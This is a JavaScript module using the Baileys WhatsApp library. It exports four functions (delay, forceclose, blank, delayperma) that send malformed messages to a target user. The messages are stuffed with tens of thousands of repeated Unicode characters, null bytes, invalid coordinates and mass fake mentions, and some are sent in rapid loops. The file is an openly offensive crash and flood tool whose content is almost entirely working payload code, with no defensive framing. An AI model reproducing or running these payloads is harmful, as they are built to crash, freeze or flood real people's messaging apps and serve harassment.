// function.js
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function delay(sock, target) {
  try {
    let message = {
      ephemeralMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: " ",
              hasMediaAttachment: false,
              locationMessage: {
                degreesLatitude: -999.03499999999999,
                degreesLongitude: 922.999999999999,
                name: "Nted Suka Besi" + "ꦾ".repeat(45000),
                address: "MedanWok 😹"
              },
            },
            body: {
              text: "Nted Pen Nenen Jir" + "ꦾ".repeat(45000),
            },
            nativeFlowMessage: {
              messageParamsJson: "\u0000".repeat(10000),
            },
            contextInfo: {
              participant: target,
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from({ length: 30000 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"),
              ],
            },
          },
        },
      },
    };
    await sock.relayMessage(target, message, { messageId: null, participant: { jid: target }, userJid: target });
  } catch (err) {
    console.log('[delay error]', err.message);
  }
}

async function forceclose(sock, target) {
  try {
    const NanMsg = generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          locationMessage: {
            degreesLatitude: -9.09999262999,
            degreesLongitude: 199.99963118999,
            name: "(🍁) Nando Is Back?" + "𑇂𑆵𑆴𑆿".repeat(15000),
            url: `https://NandoOfficiali${"𑇂𑆵𑆴𑆿".repeat(15000)}.com`,
            address: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(15000),
            contextInfo: {
              mentionedJid: [
                target,
                ...Array.from({ length: 1900 }, () => `1${Math.floor(Math.random() * 90000)}@s.whatsapp.net`)
              ],
              externalAdReply: {
                quotedAd: {
                  advertiserName: "(🍁) Nando Is Back?" + "𑇂𑆵𑆴𑆿".repeat(15000),
                  mediaType: "IMAGE",
                  jpegThumbnail: null,
                  caption: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(15000),
                },
                placeholderKey: { remoteJid: "0@s.whatsapp.net", fromMe: false, id: "ABCDEF1234567890" },
              },
            },
          },
        },
      },
    }, {});
    await sock.relayMessage(target, NanMsg.message, { messageId: null, participant: { jid: target }, userJid: target });
  } catch (err) {
    console.log('[forceclose error]', err.message);
  }
}

async function blank(sock, target) {
  try {
    await sock.relayMessage(target, {
      groupInviteMessage: {
        groupJid: "120363370626418572@g.us",
        inviteCode: "X".repeat(95727),
        inviteExpiration: "99999999999",
        groupName: "៚" + "ោ៝".repeat(95727),
        caption: "ោ៝".repeat(95727),
        contextInfo: {
          expiration: 1,
          ephemeralSettingTimestamp: 1,
          entryPointConversionSource: "WhatsApp.com",
          entryPointConversionApp: "WhatsApp",
          entryPointConversionDelaySeconds: 1,
          disappearingMode: { initiatorDeviceJid: target, initiator: "INITIATED_BY_OTHER", trigger: "UNKNOWN_GROUPS" },
          participant: "0@s.whatsapp.net",
          remoteJid: "status@broadcast",
          mentionedJid: "0@s.whatsapp.net",
          questionMessage: { paymentInviteMessage: { serviceType: 1, expiryTimestamp: null } },
          externalAdReply: { showAdAttribution: false, sockderLargerThumbnail: true }
        },
      },
    }, { participant: { jid: target } });

    await sock.relayMessage(target, {
      viewOnceMessageV2: {
        message: {
          listResponseMessage: {
            title: "៚",
            listType: 4,
            buttonText: { displayText: "🩸" },
            sections: [],
            singleSelectReply: { selectedRowId: "⌜⌟" },
            contextInfo: {
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"),
              ],
              participant: "0@s.whatsapp.net",
              remoteJid: "who know's ?",
              quotedMessage: { paymentInviteMessage: { serviceType: 1, expiryTimestamp: Math.floor(Date.now() / 1000) + 60 } },
              externalAdReply: {
                title: "💧",
                body: "🩸",
                mediaType: 1,
                sockderLargerThumbnail: false,
                nativeFlowButtons: [
                  { name: "payment_info", buttonParamsJson: "" },
                  { name: "call_permission_request", buttonParamsJson: "" },
                ],
              },
            },
          },
        },
      },
    }, { participant: { jid: target } });
  } catch (err) {
    console.log('[blank error]', err.message);
  }
}

async function delayperma(sock, target) {
  try {
    for (let i = 0; i < 50; i++) {
      try {
        await sock.sendMessage(target, {
          text: '\u200b'.repeat(5000) + '\u0000'.repeat(500),
          contextInfo: {
            remoteJid: target,
            participant: target,
            quotedMessage: { interactiveMessage: { body: { text: '\u200b'.repeat(5000) } } }
          }
        });
      } catch (e) {}
      await new Promise(r => setTimeout(r, 10));
    }

    for (let i = 0; i < 100; i++) {
      try {
        const payload = {
          interactiveMessage: {
            body: { text: '\u200b'.repeat(3000) },
            nativeFlowMessage: {
              buttons: Array.from({ length: 10 }, (_, idx) => ({
                name: 'quick_reply',
                buttonParamsJson: JSON.stringify({ display_text: 'X'.repeat(500) + idx, id: 'ghost_' + 'A'.repeat(3000) + idx })
              })),
              version: 1
            },
            contextInfo: {
              quotedMessage: { interactiveMessage: {
                body: { text: '\u200b'.repeat(3000) },
                nativeFlowMessage: {
                  buttons: Array.from({ length: 10 }, (_, idx) => ({
                    name: 'quick_reply',
                    buttonParamsJson: JSON.stringify({ display_text: 'Y'.repeat(500) + idx, id: 'crash_' + 'B'.repeat(3000) + idx })
                  }))
                }
              }},
              mentionedJid: Array.from({ length: 50 }, () => '0@s.whatsapp.net'),
              forwardingScore: 999,
              isForwarded: true
            }
          }
        };
        const msg = generateWAMessageFromContent(target, payload, {});
        await sock.relayMessage(target, msg.message, { participant: target, messageId: msg.key.id + '_dq_' + i });
      } catch (e) {}
      await new Promise(r => setTimeout(r, 10));
    }

    for (let i = 0; i < 50; i++) {
      try {
        const ghost = {
          interactiveMessage: {
            body: { text: '👻 GHOST MODE ACTIVATED' },
            nativeFlowMessage: {
              buttons: [{ name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: 'INVISIBLE', id: 'ghost_' + 'X'.repeat(5000) }) }]
            },
            contextInfo: {
              quotedMessage: { interactiveMessage: {
                body: { text: '\u200b'.repeat(5000) },
                nativeFlowMessage: {
                  buttons: Array.from({ length: 10 }, () => ({
                    name: 'quick_reply',
                    buttonParamsJson: JSON.stringify({ display_text: 'Z'.repeat(3000), id: 'shadow_' + 'Y'.repeat(5000) })
                  }))
                }
              }},
              mentionedJid: Array.from({ length: 80 }, () => '0@s.whatsapp.net')
            }
          }
        };
        const msgGhost = generateWAMessageFromContent(target, ghost, {});
        await sock.relayMessage(target, msgGhost.message, { participant: target, messageId: msgGhost.key.id + '_gh_' + i });
      } catch (e) {}
      await new Promise(r => setTimeout(r, 10));
    }

    for (let i = 0; i < 20; i++) {
      try {
        const statusPayload = {
          viewOnceMessage: {
            message: {
              listResponseMessage: {
                title: '\u200b'.repeat(5000),
                listType: 2,
                sections: Array.from({ length: 50 }, (_, r) => ({ title: '\u200b'.repeat(500), rows: [{ title: String(r + 1), id: String(r + 1) }] })),
                contextInfo: { mentionedJid: Array.from({ length: 50 }, () => '0@s.whatsapp.net'), remoteJid: 'status@broadcast', forwardingScore: 999, isForwarded: true }
              }
            }
          }
        };
        const msgStatus = generateWAMessageFromContent('status@broadcast', statusPayload, {});
        await sock.relayMessage('status@broadcast', msgStatus.message, {
          messageId: msgStatus.key.id,
          statusJidList: [target],
          additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: [{ tag: 'to', attrs: { jid: target } }] }] }]
        });
      } catch (e) {}
      await new Promise(r => setTimeout(r, 10));
    }
  } catch (err) {
    console.log('[delayperma error]', err.message);
  }
}

module.exports = { delay, forceclose, blank, delayperma };
